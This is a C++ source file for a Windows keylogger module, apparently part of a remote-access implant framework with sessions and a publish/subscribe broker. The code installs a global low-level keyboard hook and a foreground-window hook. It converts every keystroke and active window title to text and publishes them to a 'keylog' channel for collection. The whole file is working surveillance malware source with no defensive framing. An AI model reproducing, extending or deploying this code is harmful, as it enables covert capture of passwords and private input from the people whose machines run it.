#include "modules/keylogger.hpp"
#include "core/session.hpp"
#include "core/pubsub_broker.hpp"
#include <thread>
#include <mutex>
#include <iostream>

static HHOOK g_keyhook = nullptr;
static HWINEVENTHOOK g_winHook = nullptr;
static int g_instance_count = 0;
static std::mutex g_mtx;
static std::thread g_thread;
static DWORD g_thread_id = 0;

// -------------------------------- PRIVATE METHODS --------------------------------

std::string log_keystroke(int key) {
    std::string tmp;
    if (key == VK_BACK) 														    tmp = "[BACKSPACE]";
        else if (key == VK_RETURN) 													tmp = "[ENTER]";
        else if (key == VK_SPACE) 													tmp = "[SPACE]";
        else if (key == VK_TAB)														tmp = "[TAB]";
        else if (key == VK_SHIFT || key == VK_LSHIFT || key == VK_RSHIFT) 			tmp = "[SHIFT]";
        else if (key == VK_CONTROL || key == VK_LCONTROL || key == VK_RCONTROL)		tmp = "[CTRL]";
        else if (key == VK_MENU || key == VK_LMENU || key == VK_RMENU)				tmp = "[ALT]";
        else if (key == VK_ESCAPE) 													tmp = "[ESC]";
        else if (key == VK_OEM_PERIOD)												tmp = ".";
        else if (key == VK_OEM_COMMA)												tmp = ",";
        else if (key == VK_OEM_1)													tmp = ";";
        else if (key == VK_OEM_2)													tmp = "/";
        else if (key == VK_OEM_3)													tmp = "`";
        else if (key == VK_OEM_4)													tmp = "[";
        else if (key == VK_OEM_5)													tmp = "\\";
        else if (key == VK_OEM_6)													tmp = "]";
        else if (key == VK_OEM_7)													tmp = "'";
        else if (key == VK_OEM_MINUS)												tmp = "-";
        else if (key == VK_OEM_PLUS)												tmp = "=";
        else if (key == VK_CAPITAL)													tmp = "[CAPSLOCK]";
        else if (key == VK_DELETE)													tmp = "[DELETE]";
        else if (key == VK_HOME)													tmp = "[HOME]";
        else if (key == VK_END)														tmp = "[END]";
        else if (key == VK_PRIOR)													tmp = "[PAGEUP]";
        else if (key == VK_NEXT)													tmp = "[PAGEDOWN]";
        else if (key == VK_LEFT)													tmp = "[LEFT]";
        else if (key == VK_RIGHT)													tmp = "[RIGHT]";
        else if (key == VK_UP)														tmp = "[UP]";
        else if (key == VK_DOWN)													tmp = "[DOWN]";
        else if (key >= VK_F1 && key <= VK_F12)										tmp = "[F" + std::to_string(key - VK_F1 + 1) + "]";
        else if (key >= VK_NUMPAD0 && key <= VK_NUMPAD9)						    tmp = std::to_string(key - VK_NUMPAD0);
        else if (key >= 'A' && key <= 'Z') 											tmp = char(key);
        else if (key >= '0' && key <= '9') 											tmp = char(key);
        else																		tmp = "[" + std::to_string(key) + "]";
    
    return tmp;
}
LRESULT CALLBACK keyboard_proc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode >= 0 && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT* pKeyboard = (KBDLLHOOKSTRUCT*)lParam;
        int key = pKeyboard->vkCode;
        std::string log = log_keystroke(key);

        PubSubBroker::get_instance().publish("keylog", (const uint8_t*)log.c_str(), log.size(), true);
    }
    return CallNextHookEx(NULL, nCode, wParam, lParam);
}
void CALLBACK winevent_proc(HWINEVENTHOOK hook, DWORD event, HWND hwnd, LONG idObject, LONG idChild, DWORD dwEventThread, DWORD dwmsEventTime) {
    if (idObject != OBJID_WINDOW || !hwnd)
        return;

    // Get title
    wchar_t title[256];
    GetWindowTextW(hwnd, title, sizeof(title) / sizeof(wchar_t));
    if (title[0] == L'\0') return;
    int size = WideCharToMultiByte(CP_UTF8, 0, title, -1, NULL, 0, NULL, NULL);
    
    std::string res(size - 1, 0);
    WideCharToMultiByte(CP_UTF8, 0, title, -1, res.data(), size, NULL, NULL);
    
    std::string payload = "\n[ " + res + " ]\n";
    if (res == "Task Switching") return; // Ignore Alt+Tab window
    PubSubBroker::get_instance().publish("keylog", (const uint8_t*)payload.c_str(), payload.size(), true);
}
void HookThreadLoop() {
    g_keyhook = SetWindowsHookEx(WH_KEYBOARD_LL, keyboard_proc, NULL, 0);
    g_winHook = SetWinEventHook(
        EVENT_SYSTEM_FOREGROUND,
        EVENT_SYSTEM_FOREGROUND,
        NULL,
        winevent_proc,
        0, 0,
        WINEVENT_OUTOFCONTEXT | WINEVENT_SKIPOWNPROCESS
    );

    g_thread_id = GetCurrentThreadId();
    
    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        if (msg.message == WM_QUIT) break;
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    if (g_keyhook) { UnhookWindowsHookEx(g_keyhook); g_keyhook = nullptr; }
    if (g_winHook) { UnhookWinEvent(g_winHook); g_winHook = nullptr; }

    g_thread_id = 0;
}


// -------------------------------- PUBLIC METHODS --------------------------------
KeyLogger::KeyLogger(std::weak_ptr<Session> session) : m_session(session), m_running(true) {}
KeyLogger::~KeyLogger() {
    stop("", {});
}

void KeyLogger::start(const std::string& sub_action, const std::vector<std::string>& args) {
    {
        std::lock_guard<std::mutex> lock(g_mtx);
        if (g_instance_count == 0) {
            if (g_thread.joinable()) g_thread.join();
            g_thread = std::thread(HookThreadLoop);

            // Wait for thread to initialize hook
            std::this_thread::sleep_for(std::chrono::milliseconds(100));
        }
        g_instance_count++;
    }
    m_running = true;
    while(m_running) std::this_thread::sleep_for(std::chrono::milliseconds(100));
}
void KeyLogger::stop(const std::string& sub_action, const std::vector<std::string>& args) {
    if (!m_running) return;
    m_running = false;

    std::lock_guard<std::mutex> lock(g_mtx);
    if (g_instance_count > 0) {
        g_instance_count--;
        if (g_instance_count == 0) {
            if (g_thread_id != 0) PostThreadMessage(g_thread_id, WM_QUIT, 0, 0);
            if (g_thread.joinable()) g_thread.join();
            g_thread_id = 0;
        }
    }
}
void KeyLogger::run(const std::string& sub_action, const std::vector<std::string>& args) {}